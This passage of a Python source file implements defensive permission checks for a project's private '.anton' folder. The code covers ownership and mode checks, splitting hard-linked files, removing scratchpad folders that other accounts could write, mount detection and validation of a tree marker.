    fd = _kept_in_the_held_folder(folder, dir_open(folder, name, _APPEND), made=False)
    if folder.fd is not None and not os.path.samestat(os.fstat(fd), made):
        os.close(fd)
        raise PermissionError(errno.EPERM, "the file changed while Cowork replaced it", str(path))
    logger.warning(
        _REPLACED_BEFORE_APPENDING[reason],
        shown_from_home(path),
        extra={"event": "file_replaced_before_writing", "reason": reason},
    )
    return fd


def _why_not_appended_to(folder: PinnedDir, name: str, *, seen: os.stat_result, owners: bool) -> str | None:
    """Why open_the_users_file_to_append replaces the entry ``name`` in ``folder``, which lstat found as ``seen``; None when it appends to it.

    With ``owners`` the entry must also be the user's own with one name.
    """
    if _is_link(seen) or not stat.S_ISREG(seen.st_mode):
        return "not_the_users"
    if not owners:
        return None
    if not _entry_is_the_users(folder, name, seen=seen, follow_links=False):
        return "not_the_users"
    if seen.st_nlink > 1 and not _is_own_hard_link(seen):
        return "second_name"
    return None


def _copy_the_users_bytes(folder: PinnedDir, name: str, *, seen: os.stat_result, into: BinaryIO) -> None:
    """Copy the bytes of the user's own file ``name`` in ``folder``, which lstat found as ``seen``, into ``into``.

    The file is opened without following a link, and on POSIX it must be
    the file the lstat saw, or the copy raises.
    """
    fd = dir_open(folder, name, os.O_RDONLY | O_NOFOLLOW | O_NONBLOCK)
    with os.fdopen(fd, "rb") as source:
        if folder.fd is not None and not os.path.samestat(os.fstat(fd), seen):
            raise PermissionError(errno.EPERM, "the file changed while Cowork copied it", name)
        shutil.copyfileobj(source, into)


def _entry_is_the_users(folder: PinnedDir, name: str, *, seen: os.stat_result, follow_links: bool) -> bool:
    """Whether the entry ``name`` in ``folder``, which lstat found as ``seen``, is a file of the user's own (is_the_users_file).

    Without ``follow_links`` a link never is. On POSIX, when the entry or its
    target reports another account, a probe file made in ``folder`` tells a
    filesystem that records no owner from a real foreign owner
    (_records_no_owner), as for a private folder.
    """
    if _is_link(seen) and not follow_links:
        return False
    return _the_users_entry(folder, name, seen=seen) is not None


def _the_users_entry(folder: PinnedDir, name: str, *, seen: os.stat_result) -> os.stat_result | None:
    """The stat of the regular file that the entry ``name`` in ``folder``, which lstat found as ``seen``, is or links to, when it is a file of the user's own; None when it isn't.

    _entry_is_the_users with ``follow_links``. A link is followed once, and
    the stat returned is the one judged, so a reader can tell that file from
    one put at the name after the check (read_settings_file).
    """
    link = _is_link(seen)
    target = dir_stat(folder, name, follow_symlinks=True) if link else seen
    if not stat.S_ISREG(target.st_mode):
        return None
    if os.name == "nt":
        return target if _windows_file_is_the_users(folder.path / name, link=link, strict=True) else None
    euid = os.geteuid()
    if (seen.st_uid == euid and target.st_uid == euid) or _records_no_owner(folder):
        return target
    return None


def _cut_second_name(
    folder: PinnedDir, name: str, *, seen: os.stat_result, relative: str, modes_kept: bool
) -> None:
    """Rewrite ``name`` in ``folder`` as a single-name file with the same bytes.

    The new file keeps the owner's mode bits, such as an executable's execute
    bit, and is at least 0600; group and other get none. anton's
    ``cut_extra_names`` keeps the same bits. The file's other name keeps the
    old file, so nothing the server or anton writes here reaches it any more.
    The bytes are copied in parts, so a large file is never held in memory.

    The copy is written to ``<name>.<hex>.tmp`` beside the file, the name
    anton's cut and cowork's give theirs. A cut a kill stops then leaves a
    ``.env`` copy that ``.gitignore``'s ``.env*`` still keeps out of git, and
    that anton's sweep of stale ``<name>.*.tmp`` files removes. On Windows a
    read-only file, such as a hard-linked object in a local git clone, is
    replaced by handle (_replace_read_only_on_windows), so its other name
    stays read-only wherever Windows can rename by handle.

    A file the user can't read or can't rewrite is refused, named by
    ``relative``. So is a POSIX name that holds a backslash, which the pinned
    writes refuse as a path.
    """
    if not is_child_name(name):
        raise PrivateFolderRefused(
            f"Cowork can't give {relative} in the project a name of its own, because its name holds "
            "a backslash. Rename the file, or remove it, and try again.",
            reason="second_name_not_cut",
        )
    try:
        fd = dir_open(folder, name, os.O_RDONLY | O_NOFOLLOW | O_NONBLOCK)
    except PermissionError as exc:
        raise PrivateFolderRefused(
            f"Cowork can't read {relative} in the project to make it private, because your "
            "account has no read access to it. Give your account read access, or remove it, "
            "and try again.",
            reason="second_name_not_cut",
        ) from exc
    source = os.fdopen(fd, "rb")
    try:
        # On POSIX, the same file the lstat saw, not one swapped in after it.
        # On Windows the folder is held open and its list keeps other accounts
        # out, so nobody else can swap the entry.
        if folder.fd is not None and not os.path.samestat(os.fstat(fd), seen):
            raise PrivateFolderRefused(
                f"{relative} in the project changed while Cowork checked it. Try again.",
                reason="walk_not_finished",
            )
        replace = dir_replace
        if os.name == "nt" and seen.st_file_attributes & stat.FILE_ATTRIBUTE_READONLY:
            replace = _replace_read_only_on_windows
        try:
            with dir_atomic_writer(
                folder,
                name,
                mode=(stat.S_IMODE(seen.st_mode) & 0o700) | 0o600,
                require_mode=modes_kept,
                temp_prefix="",
                replace=replace,
            ) as copy:
                shutil.copyfileobj(source, copy)
                # Windows won't rename a file over one that is still open.
                source.close()
        except OSError as exc:
            raise PrivateFolderRefused(
                f"Cowork can't give {relative} in the project a name of its own, so it can't keep it "
                f"private ({exc.strerror or exc}). Check that your account can change the folder that "
                "holds it, or remove the file, and try again.",
                reason="second_name_not_cut",
            ) from exc
    finally:
        source.close()


def _check_tree_once(anton: _Protected, *, relative: str, closed_this_run: bool) -> None:
    """Check every entry below the project's private .anton, once.

    _check_entries checks only the names the server and anton use, but an
    older .anton can hold entries another account put deeper while it was
    open, such as a module in a scratchpad's venv that a turn's code imports.
    The walk runs after .anton is private, so no other account can add an
    entry once it has passed, and its marker (PRIVATE_TREE_MARKER) then keeps
    it from running again. With ``closed_this_run``, this use had to close
    .anton or .anton/memory again, as for a copied or restored project whose
    .anton took its parent's list: another account may have added an entry
    while it was open, so the marker counts for nothing and the walk runs.
    anton's walk reads the marker by the same rule.

    Each entry is read without following a link. The walk never enters a
    link, a junction or another name surrogate, and never leaves .anton's
    device. It does enter a Windows reparse point of any other kind, such as
    a OneDrive folder, as anton's walk does: the two walks share the marker,
    so each must check the folders the other would. An entry another account
    owns is refused, naming it, and a link counts by its own owner, since its
    target is not followed. The owner is compared before the device, so a
    folder below .anton that another device is mounted on is refused when
    another account owns the mounted root, and otherwise passed but not
    entered. On POSIX, where the filesystem keeps modes, each folder the walk
    enters loses its group and other bits before the walk lists it
    (_close_for_the_walk), so another account that holds a working folder or
    a descriptor in a folder made 0775 below can add no entry after the walk
    has passed it. An entry the walk may not read is refused, naming
    it as possibly another account's. A file of the user's with a second name
    is rewritten as a single-name file (_cut_second_name), unless only the
    user can have made that name (_is_own_hard_link). Where the filesystem
    records no owner, only that last rule applies. Before the walk, the
    scratchpad's folders are removed when another account could write them
    (_remove_scratchpad_folders_others_could_write), as anton's walk removes
    them, so nothing another account wrote there runs as the user.

    A walk that can't finish raises PrivateFolderRefused naming the entry it
    stopped at, and leaves no marker, so the next use walks again. It has no
    time limit, since a walk cut short could only refuse a tree it hadn't
    finished, and it never runs on the event loop: the harness calls
    private_project_folder through run_efs (_initialize_workspace), the files
    API and memory routes through run_efs_unit, and the artifact routes reach
    check_before_reading through run_efs, run_in_threadpool or a sync
    route's worker thread (preview_artifact, preview_mount_endpoint and
    open_artifact run resolve_artifact_path through run_efs, and
    reveal_artifact through run_in_threadpool). The caller holds the
    folder's _entry_checks_lock, so two first uses of one .anton at once walk
    one after the other, and the second finds the first's marker.
    """
    if not closed_this_run and _has_tree_marker(anton, relative=relative):
        return
    # Even in a private folder, splitting a hard-linked marker would give
    # it one name and mode 0600 before the rest of the walk had succeeded.
    try:
        _invalidate_walk(anton.folder, modes_kept=anton.modes_kept)
    except OSError as exc:
        raise _permissions_not_changed(relative, exc) from exc
    _remove_scratchpad_folders_others_could_write(anton, relative=relative)
    if os.name == "nt":
        _walk_windows_tree(anton.folder.path, relative=relative, owners_kept=anton.owners_kept)
    else:
        _walk_posix_tree(
            anton.folder, relative=relative, owners_kept=anton.owners_kept, modes_kept=anton.modes_kept
        )
    _leave_tree_marker(anton, relative=relative)


def _remove_scratchpad_folders_others_could_write(anton: _Protected, *, relative: str) -> None:
    """Remove the scratchpad's folders in the private ``relative`` folder when another account could write one of them, or an entry below it.

    _check_tree_once runs it before its walk, by anton's rule for the same
    folders (anton's _remove_folders_others_could_write). A scratchpad
    environment or saved session that another account could write may hold
    its code, which no owner shows, and the next scratchpad would run it as
    the user. The scratchpad makes both folders again when they are missing.
    Each name is read by lstat: a link, or a folder another device is
    mounted on, is left to the walk, never followed or entered. On macOS and
    Linux the folders are read and removed through the folder's descriptor,
    and they are removed only on proven exposure (_scratchpad_exposure):
    another account owns an entry, or can write it by its other bits, or by
    its group bits with another account in its group. A group of the user's
    alone, as Ubuntu's umask of 002 gives each new folder, removes nothing.
    A link below them counts for nothing, and an entry Cowork can't read is
    not proven: the folders are kept, with a warning that names it, and the
    walk then decides on it. Where the filesystem keeps no modes, they say
    nothing about other accounts either, and nothing is removed. On Windows
    a mode never says
    who could write, so the folders are removed when .anton sits outside the
    user's profile, where the list a folder inherits there, such as from
    ``C:\\``, let other accounts write until the owner-only list went on; the
    profile's own list kept them out of a folder inside it.

    One warning says what was removed. A folder that can't be removed, such
    as one that holds a folder another account owns, refuses .anton with a
    message that names it and says to remove it, and the walk then leaves no
    marker, so the next use tries again.
    """
    folder = anton.folder
    device = os.fstat(folder.fd).st_dev if folder.fd is not None else os.lstat(folder.path).st_dev
    present: list[str] = []
    for name in _SCRATCHPAD_FOLDERS:
        entry = f"{relative}/{name}"
        try:
            seen = dir_lstat(folder, name)
            if stat.S_ISDIR(seen.st_mode) and not _is_link(seen) and seen.st_dev == device:
                if not _mounted_entry(folder.fd, name, _mount_id(folder.fd)):
                    present.append(name)
        except FileNotFoundError:
            continue
        except OSError as exc:
            raise PrivateFolderRefused(
                _walk_not_finished(relative, entry=entry, cause=exc.strerror or str(exc)), reason="walk_not_finished"
            ) from exc
    if not present:
        return
    if folder.fd is None:
        if _in_the_windows_profile(folder.path):
            return
    elif not anton.modes_kept:
        return
    else:
        unread: str | None = None
        for name in present:
            found = _scratchpad_exposure(folder, name, relative=relative, device=device)
            if found.exposed:
                break
            unread = unread or found.unread
        else:
            if unread is not None:
                logger.warning(
                    "Kept a project's scratchpad sessions and environments: Cowork can't read %s to check whether "
                    "another account could write it",
                    unread,
                    extra={"event": "scratchpad_folders_not_proven", "reason": "unreadable"},
                )
            return
    for name in present:
        try:
            _remove_scratchpad_entry(folder, name, device=device)
        except OSError as exc:
            raise PrivateFolderRefused(_not_removed(f"{relative}/{name}", exc), reason="not_removed") from exc
    logger.warning(
        "Removed a project's scratchpad sessions and environments, which other accounts could write; "
        "the scratchpad makes them again",
        extra={"event": "scratchpad_folders_removed", "count": len(present)},
    )


def _mount_id(fd: int | None) -> str | None:
    """Linux mount identity, including bind mounts that retain the same st_dev.

    None off Linux, and where Linux gives no mount ID: with no /proc, whose
    fdinfo then can't be opened (FileNotFoundError), or on a kernel whose
    fdinfo has no ``mnt_id:`` line, such as Linux before 3.15 or an older
    gVisor sandbox. Such a system gives no ID for any descriptor, so each
    caller's st_dev check is then the only boundary, and a bind mount of the
    same filesystem below a walked or removed folder counts as part of it.
    Only the user or root can mount one there. Every other error, such as
    EMFILE or EACCES, raises: an ID missing for one descriptor beside
    another's would read as another mount, and the walk would pass that
    folder by unchecked.
    """
    if fd is None or not sys.platform.startswith("linux"):
        return None
    try:
        info = open(f"/proc/self/fdinfo/{fd}", encoding="ascii")
    except FileNotFoundError:
        return None
    with info:
        for line in info:
            if line.startswith("mnt_id:"):
                return line.split()[1]
    return None


def _mounted_entry(parent_fd: int | None, name: str, parent_mount: str | None) -> bool:
    """Check the mount of the entry itself, including a single-file Linux bind mount."""
    if parent_mount is None:
        return False
    # O_PATH needs no read permission and never opens a device for I/O.
    fd = open_fd(name, _OPEN_TO_NAME, dir_fd=parent_fd)
    try:
        return _mount_id(fd) != parent_mount
    finally:
        os.close(fd)


def _remove_scratchpad_entry(parent: PinnedDir, name: str, *, device: int) -> None:
    """Remove a scratchpad entry without descending into a mount or following a link."""
    seen = dir_lstat(parent, name)
    if seen.st_dev != device or getattr(seen, "st_reparse_tag", 0) == getattr(stat, "IO_REPARSE_TAG_MOUNT_POINT", -1):
        raise OSError(errno.EXDEV, "scratchpad contains a mounted folder", name)
    if _is_link(seen) or not stat.S_ISDIR(seen.st_mode):
        dir_unlink(parent, name)
        return
    with ExitStack() as held:
        child = held.enter_context(closing(open_pinned_child(parent, name)))
        if os.name == "nt":
            held.enter_context(_windows_directory(child.path, link_refusal=_is_a_link(str(child.path))))
        current = os.fstat(child.fd) if child.fd is not None else child.path.lstat()
        if current.st_dev != device or not os.path.samestat(current, seen):
            raise OSError(errno.EXDEV, "scratchpad folder changed during cleanup", name)
        if _mount_id(child.fd) != _mount_id(parent.fd):
            raise OSError(errno.EXDEV, "scratchpad contains a mounted folder", name)
        with dir_scandir(child) as entries:
            for entry in entries:
                _remove_scratchpad_entry(child, entry.name, device=device)
    dir_rmdir(parent, name)


class _ScratchpadExposure(NamedTuple):
    """What _scratchpad_exposure found in one scratchpad folder."""

    #: Whether another account could write the folder or an entry below it.
    exposed: bool
    #: The first entry this account couldn't read or list, relative to the
    #: project, or None; it proves nothing either way.
    unread: str | None = None


def _scratchpad_exposure(folder: PinnedDir, name: str, *, relative: str, device: int) -> _ScratchpadExposure:
    """Whether another account could write the folder ``name`` in the open POSIX ``folder``, or an entry below it.

    An entry is exposed by the proven-exposure rule (account_directory.exposure_of):
    another account owns it, or it has the other-write bit, or it has the
    group-write bit and its group has a member other than the user and the
    administrators, or members nobody can name. The account directory is
    read only for such an owner or such a group. Nothing is followed: a link
    counts for nothing, so it is passed over, and a folder on another device
    or mount is not entered. An entry gone since its folder was listed is
    passed over. An entry this account may not read or list is not proven:
    it is passed over and named in ``unread``, for the caller's one warning,
    and the walk that follows decides on it. Any other error refuses as a
    walk that couldn't finish, naming the scratchpad folder.
    """
    failed: list[OSError] = []
    unread: list[str] = []

    def not_listed(exc: OSError) -> None:
        """os.fwalk's ``onerror``: name a folder this account may not list in ``unread``, and keep any other error for the refusal below."""
        if isinstance(exc, PermissionError):
            unread.append(os.fsdecode(exc.filename) if exc.filename is not None else name)
        else:
            failed.append(exc)

    try:
        mount = _mount_id(folder.fd)
        with closing(os.fwalk(name, dir_fd=folder.fd, follow_symlinks=False, onerror=not_listed)) as walk:
            for below, folders, files, below_fd in walk:
                if _mount_id(below_fd) != mount:
                    folders.clear()
                    continue
                if exposure_of(os.fstat(below_fd)) is not None:
                    return _ScratchpadExposure(exposed=True)
                entered: list[str] = []
                for entry in (*folders, *files):
                    try:
                        seen = os.stat(entry, dir_fd=below_fd, follow_symlinks=False)
                        if seen.st_dev != device or stat.S_ISLNK(seen.st_mode):
                            continue
                        is_directory = stat.S_ISDIR(seen.st_mode)
                        exposed = exposure_of(seen) is not None
                        if not (exposed or is_directory) or _mounted_entry(below_fd, entry, mount):
                            continue
                    except FileNotFoundError:
                        continue
                    except PermissionError:
                        unread.append(f"{below}/{entry}")
                        continue
                    if exposed:
                        return _ScratchpadExposure(exposed=True)
                    # Asked here, so the warning can name the folder by its
                    # path; the walk's own error names only its last part.
                    if not os.access(entry, os.R_OK | os.X_OK, dir_fd=below_fd, follow_symlinks=False):
                        unread.append(f"{below}/{entry}")
                        continue
                    entered.append(entry)
                folders[:] = entered
                if failed:
                    break
    except FileNotFoundError:
        return _ScratchpadExposure(exposed=False)
    except OSError as exc:
        not_listed(exc)
    if failed:
        exc = failed[0]
        raise PrivateFolderRefused(
            _walk_not_finished(relative, entry=f"{relative}/{name}", cause=exc.strerror or str(exc)),
            reason="walk_not_finished",
        ) from exc
    return _ScratchpadExposure(exposed=False, unread=f"{relative}/{unread[0]}" if unread else None)


def _in_the_windows_profile(path: Path) -> bool:
    """Whether ``path`` sits in the user's Windows profile once resolved, ignoring case, as anton's keeps_profile_list asks."""
    resolved = os.path.normcase(os.path.realpath(path))
    profile = os.path.normcase(os.path.realpath(Path.home()))
    try:
        return os.path.commonpath([resolved, profile]) == profile
    except ValueError:
        # Different drives.
        return False


@contextmanager
def _hold_tree_check(folder: PinnedDir) -> Iterator[None]:
    """Serialize desktop checks with the CLI through the open .anton directory.

    Keep a duplicate until the lock is released, even if opening the private
    child fails and closes its handle. Volumes without advisory locks still
    use the per-project process lock and durable marker invalidation.
    """
    import fcntl

    fd = os.dup(folder.fd)
    try:
        try:
            fcntl.flock(fd, fcntl.LOCK_EX)
        except OSError as exc:
            if exc.errno not in (errno.ENOTSUP, errno.EOPNOTSUPP, errno.ENOSYS):
                raise
            yield
        else:
            try:
                yield
            finally:
                fcntl.flock(fd, fcntl.LOCK_UN)
    finally:
        os.close(fd)


def _invalidate_walk(root: PinnedDir, *, modes_kept: bool) -> None:
    """Invalidate old receipts, including aliases that the walk could make valid."""
    protected = _Protected(root, owners_kept=True, modes_kept=modes_kept, closed_this_run=False)
    removed = False
    for name in _TREE_MARKERS:
        if _is_tree_marker(protected, name, relative=f".anton/{name}", invalidating=True):
            dir_unlink(root, name)
            removed = True
    if removed:
        dir_fsync(root)


def _has_tree_marker(anton: _Protected, *, relative: str) -> bool:
    """Whether the private ``relative`` folder holds the walk's own marker at either of its names."""
    return any(_is_tree_marker(anton, name, relative=f"{relative}/{name}") for name in _TREE_MARKERS)


def _entry_checks_lock(folder: PinnedDir) -> threading.Lock:
    """The lock this process holds while it checks the entries in the open private ``folder``.

    It is keyed by the folder itself, its device and file number (on Windows
    its volume serial and file index), so two paths to one folder share it.
    A volume that gives no file number keys it by the path instead. Each
    folder has its own, so a long first walk of one project never holds up
    another project's.
    """
    # On Windows the caller holds the folder open (_windows_directory), so
    # the path names the folder that was checked, and lstat reads that folder
    # itself even when it carries a cloud file's reparse point.
    st = os.fstat(folder.fd) if folder.fd is not None else os.lstat(folder.path)
    key: tuple[int, int] | str = (
        (st.st_dev, st.st_ino) if st.st_ino else os.path.normcase(os.path.abspath(folder.path))
    )
    with _ENTRY_CHECKS_GUARD:
        return _ENTRY_CHECKS.setdefault(key, threading.Lock())


def _walk_posix_tree(root: PinnedDir, *, relative: str, owners_kept: bool, modes_kept: bool) -> None:
    """The walk below ``root`` on POSIX (_check_tree_once), by descriptor.

    Each folder is opened without following a link, relative to the folder
    above it, and stays open while the walk is below it. The open must reach
    the folder an lstat checked just before it (_open_posix_folder). With
    ``modes_kept``, each is closed to other accounts before it is listed.
    """
    device = os.fstat(root.fd).st_dev
    opened: list[tuple[PinnedDir, str, list[str]]] = [
        (
            root,
            relative,
            _check_posix_folder(
                root, relative=relative, top=relative, device=device, owners_kept=owners_kept, modes_kept=modes_kept
            ),
        )
    ]
    try:
        while opened:
            folder, shown, below = opened[-1]
            if not below:
                opened.pop()
                if folder is not root:
                    folder.close()
                continue
            name = below.pop()
            entry = f"{shown}/{name}"
            child = _open_posix_folder(
                folder, name, relative=entry, top=relative, device=device, owners_kept=owners_kept
            )
            if child is None:
                continue
            try:
                inside = _check_posix_folder(
                    child, relative=entry, top=relative, device=device, owners_kept=owners_kept, modes_kept=modes_kept
                )
            except BaseException:
                child.close()
                raise
            opened.append((child, entry, inside))
    finally:
        for folder, _shown, _below in opened:
            if folder is not root:
                folder.close()


def _open_posix_folder(
    folder: PinnedDir, name: str, *, relative: str, top: str, device: int, owners_kept: bool
) -> PinnedDir | None:
    """Open the folder ``name`` in ``folder`` for the walk; None when it went, or when owners aren't kept and it may not be read.

    The lstat the listing took of ``name`` can be minutes old by now, after
    the walk went through a large folder beside it, and vfat, exFAT and a
    CIFS mount with ``noserverino`` give a folder a new file number each time
    the kernel reads it back in. So the folder is checked again by an lstat
    taken just before the open: its owner, then its device, as the listing
    checks them. The open must reach the folder that lstat checked, not one
    swapped in at the name since. A swap, or a folder that is now on another
    device, refuses as a walk that couldn't finish, which leaves no marker.
    anton's ``_TreeFolder.child`` and cowork's ``enterFolder`` also compare
    the folder they open with an lstat of it.
    """
    try:
        seen = dir_lstat(folder, name)
        child = open_pinned_child(folder, name)
    except FileNotFoundError:
        return None
    except PermissionError as exc:
        if owners_kept:
            raise PrivateFolderRefused(_could_not_check(relative), reason="unreadable") from exc
        return None
    except OSError as exc:
        raise PrivateFolderRefused(
            _walk_not_finished(top, entry=relative, cause=exc.strerror or str(exc)), reason="walk_not_finished"
        ) from exc
    try:
        opened = os.fstat(child.fd)
        different_mount = _mount_id(child.fd) != _mount_id(folder.fd)
    except OSError as exc:
        child.close()
        raise PrivateFolderRefused(
            _walk_not_finished(top, entry=relative, cause=exc.strerror or str(exc)), reason="walk_not_finished"
        ) from exc
    refusal = None
    if owners_kept and seen.st_uid != os.geteuid():
        refusal = PrivateFolderRefused(_belongs_to_another_account(relative), reason="another_account")
    elif seen.st_dev != device or not os.path.samestat(opened, seen):
        refusal = PrivateFolderRefused(
            _walk_not_finished(top, entry=relative, cause="it changed while Cowork checked it"),
            reason="walk_not_finished",
        )
    if refusal is not None:
        child.close()
        raise refusal
    if different_mount:
        child.close()
        return None
    return child


def _check_posix_folder(
    folder: PinnedDir, *, relative: str, top: str, device: int, owners_kept: bool, modes_kept: bool
) -> list[str]:
    """Check each entry in the open ``folder`` for the walk, and return the names of the folders to enter.

    ``relative`` names ``folder`` relative to the project, and ``top`` the
    folder the walk started at. With ``modes_kept``, ``folder`` is closed to
    other accounts before it is listed (_close_for_the_walk). Each entry's
    owner is compared before its device, so a mount point another account
    owns is refused rather than skipped (_check_tree_once).
    """
    if modes_kept:
        _close_for_the_walk(folder, relative=relative, top=top)
    try:
        with dir_scandir(folder) as entries:
            names = sorted(entry.name for entry in entries)
    except PermissionError as exc:
        if owners_kept:
            raise PrivateFolderRefused(_could_not_check(relative), reason="unreadable") from exc
        return []
    except OSError as exc:
        raise PrivateFolderRefused(
            _walk_not_finished(top, entry=relative, cause=exc.strerror or str(exc)), reason="walk_not_finished"
        ) from exc
    euid = os.geteuid()
    below: list[str] = []
    for name in names:
        entry = f"{relative}/{name}"
        try:
            seen = dir_lstat(folder, name)
        except FileNotFoundError:
            continue
        except PermissionError as exc:
            if owners_kept:
                raise PrivateFolderRefused(_could_not_check(entry), reason="unreadable") from exc
            continue
        except OSError as exc:
            raise PrivateFolderRefused(
                _walk_not_finished(top, entry=entry, cause=exc.strerror or str(exc)), reason="walk_not_finished"
            ) from exc
        if owners_kept and seen.st_uid != euid:
            raise PrivateFolderRefused(_belongs_to_another_account(entry), reason="another_account")
        if seen.st_dev != device:
            continue
        if stat.S_ISDIR(seen.st_mode):
            below.append(name)
        elif stat.S_ISREG(seen.st_mode) and seen.st_nlink > 1 and not _is_own_hard_link(seen):
            _cut_for_the_walk(folder, name, seen=seen, relative=entry, top=top, modes_kept=modes_kept)
    return below


def _close_for_the_walk(folder: PinnedDir, *, relative: str, top: str) -> None:
    """Take the group and other bits off the open ``folder``, through its descriptor, before the walk lists it.

    A folder made under a umask of 002 is 0775. .anton is 0700 by now, but
    another account that already holds a working folder or a descriptor in
    such a folder could still add entries there after the walk has passed
    it. Closing the folder first stops that; a descriptor already open on a
    file in it can't be revoked. Files keep their modes, since a closed
    folder leaves them unreachable by name. The owner's own bits stay as
    they are. As for the pin (_make_owner_only), EPERM, ENOTSUP, EOPNOTSUPP,
    ENOSYS or a change the read-back doesn't show warn once and use the
    folder, and any other error refuses, naming the folder. A read-only disk
    (EROFS) is refused as such (_permissions_not_changed), since trying again
    can't help there.
    """
    try:
        mode = stat.S_IMODE(os.fstat(folder.fd).st_mode)
        if mode & 0o077:
            _make_owner_only(folder, path=folder.path, mode=mode & 0o700)
    except OSError as exc:
        if exc.errno == errno.EROFS:
            raise _permissions_not_changed(relative, exc) from exc
        raise PrivateFolderRefused(
            _walk_not_finished(top, entry=relative, cause=exc.strerror or str(exc)), reason="walk_not_finished"
        ) from exc


def _cut_for_the_walk(
    folder: PinnedDir, name: str, *, seen: os.stat_result, relative: str, top: str, modes_kept: bool
) -> None:
    """_cut_second_name for the walk, which names the entry in any error it stops at."""
    try:
        if _mounted_entry(folder.fd, name, _mount_id(folder.fd)):
            return
        _cut_second_name(folder, name, seen=seen, relative=relative, modes_kept=modes_kept)
    except PrivateFolderRefused:
        raise
    except FileNotFoundError:
        return
    except OSError as exc:
        raise PrivateFolderRefused(
            _walk_not_finished(top, entry=relative, cause=exc.strerror or str(exc)), reason="walk_not_finished"
        ) from exc


def _walk_windows_tree(root: Path, *, relative: str, owners_kept: bool) -> None:
    """The walk below the Windows folder ``root`` (_check_tree_once), by path.

    Paths take the ``\\\\?\\`` prefix, so an entry past 260 characters is
    read like any other. Each owner is read by a handle that opens a link or
    junction itself, never what it points to, and is compared before the
    entry's volume, as on POSIX. A link, a junction or another name surrogate
    is never entered or rewritten; a folder that is a reparse point of
    another kind, such as a OneDrive folder, is entered, as anton's walk
    enters it.
    """
    import pywintypes
    import winerror

    user_sid = _windows_user_sid(relative=relative) if owners_kept else None
    top = _extended_path(root)
    device = os.lstat(top).st_dev
    pending = [(top, relative)]
    while pending:
        folder, shown = pending.pop()
        try:
            with os.scandir(folder) as entries:
                names = sorted(entry.name for entry in entries)
        except FileNotFoundError:
            continue
        except PermissionError as exc:
            if owners_kept:
                raise PrivateFolderRefused(_could_not_check(shown), reason="unreadable") from exc
            continue
        except OSError as exc:
            raise PrivateFolderRefused(
                _walk_not_finished(relative, entry=shown, cause=exc.strerror or str(exc)), reason="walk_not_finished"
            ) from exc
        for name in names:
            path = os.path.join(folder, name)
            entry = f"{shown}/{name}"
            try:
                seen = os.lstat(path)
            except FileNotFoundError:
                continue
            except PermissionError as exc:
                if owners_kept:
                    raise PrivateFolderRefused(_could_not_check(entry), reason="unreadable") from exc
                continue
            except OSError as exc:
                raise PrivateFolderRefused(
                    _walk_not_finished(relative, entry=entry, cause=exc.strerror or str(exc)), reason="walk_not_finished"
                ) from exc
            if user_sid is not None:
                try:
                    owner = _windows_owner_sid(path, follow=False)
                except pywintypes.error as exc:
                    if exc.winerror in (winerror.ERROR_FILE_NOT_FOUND, winerror.ERROR_PATH_NOT_FOUND):
                        continue
                    if exc.winerror == winerror.ERROR_ACCESS_DENIED:
                        raise PrivateFolderRefused(_could_not_check(entry), reason="unreadable") from exc
                    raise PrivateFolderRefused(
                        _walk_not_finished(relative, entry=entry, cause=exc.strerror), reason="walk_not_finished"
                    ) from exc
                if not owner_sid_is_accepted(owner, user_sid=user_sid):
                    raise PrivateFolderRefused(_belongs_to_another_account(entry), reason="another_account")
            if _is_link(seen):
                continue
            if stat.S_ISDIR(seen.st_mode):
                if seen.st_dev == device:
                    pending.append((path, entry))
            elif stat.S_ISREG(seen.st_mode) and seen.st_nlink > 1 and not _is_own_hard_link(seen):
                _cut_for_the_walk(
                    PinnedDir(None, Path(folder)), name, seen=seen, relative=entry, top=relative, modes_kept=False
                )


def _extended_path(path: str | Path) -> str:
    """``path`` as an absolute Windows path with the ``\\\\?\\`` prefix, which lifts the 260-character limit.

    It names ntpath, which is os.path on Windows, where alone the walk calls
    it, so a test can pin a drive path and a share path on any system.
    """
    text = ntpath.abspath(path)
    if text.startswith("\\\\?\\"):
        return text
    if text.startswith("\\\\"):
        return "\\\\?\\UNC\\" + text[2:]
    return "\\\\?\\" + text


def _is_tree_marker(
    protected: _Protected, name: str, *, relative: str, invalidating: bool = False
) -> bool:
    """Whether ``name`` in the private folder holds the walk's own marker.

    It does only when it is a regular file with one name, the user owns it
    (on Windows, the user, Administrators or SYSTEM; _owns_marker), it has no
    group or other mode bits on POSIX, and it holds a marker's JSON body
    (PrivateTreeMarker). A file another account planted at the name, or
    one of the user's files renamed to it, never counts. The owner check is
    skipped where the filesystem records no owner, and the mode check where it
    keeps no modes. On Windows a marker whose owner Windows won't show the user
    is refused, named by ``relative``: only another account can arrange that.

    During invalidation, accept aliases only for removal and propagate read
    errors. A normal check treats errors as an unfinished walk.
    """
    folder = protected.folder
    try:
        seen = dir_lstat(folder, name)
    except FileNotFoundError:
        return False
    except OSError:
        if invalidating:
            raise
        return False
    if not stat.S_ISREG(seen.st_mode):
        return False
    # Only invalidation can recognize a marker with another name. The
    # outside name retains its original mode and contents.
    if seen.st_nlink > 1:
        if not invalidating:
            return False
    elif seen.st_nlink != 1:
        return False
    elif protected.modes_kept and stat.S_IMODE(seen.st_mode) & 0o077:
        return False
    if protected.owners_kept and not _owns_marker(folder, name, seen=seen, relative=relative):
        return False
    try:
        fd = dir_open(folder, name, os.O_RDONLY | O_NOFOLLOW | O_NONBLOCK)
    except FileNotFoundError:
        return False
    except OSError:
        if invalidating:
            raise
        return False
    try:
        if folder.fd is not None and not os.path.samestat(os.fstat(fd), seen):
            return False
        body = b"".join(read_bounded(fd, _MARKER_MAX_BYTES + 1))
    except FileNotFoundError:
        return False
    except OSError:
        if invalidating:
            raise
        return False
    finally:
        os.close(fd)
    if len(body) > _MARKER_MAX_BYTES:
        return False
    try:
        value = json.loads(body)
        if not isinstance(value, dict) or set(value) != {"tightenedAt"}:
            return False
        timestamp = value["tightenedAt"]
        if not isinstance(timestamp, str) or not re.fullmatch(
            r"[0-9]{4}-[0-9]{2}-[0-9]{2}T[0-9]{2}:[0-9]{2}:[0-9]{2}\.[0-9]{3}Z", timestamp
        ):
            return False
        PrivateTreeMarker.model_validate_json(body)
    except (ValueError, UnicodeDecodeError):
        return False
    return True


def _owns_marker(folder: PinnedDir, name: str, *, seen: os.stat_result, relative: str) -> bool:
    """Whether the user owns the marker ``name`` in ``folder`` (on Windows, the user, Administrators or SYSTEM).

    On POSIX only the user's own uid counts, so root's marker doesn't. On
    Windows an elevated run's files belong to Administrators, which counts
    like root, and a marker whose owner Windows won't show the user refuses
    the folder, named by ``relative``.
    """
    if os.name != "nt":
        return seen.st_uid == os.geteuid()
    import pywintypes
    import winerror

    try:
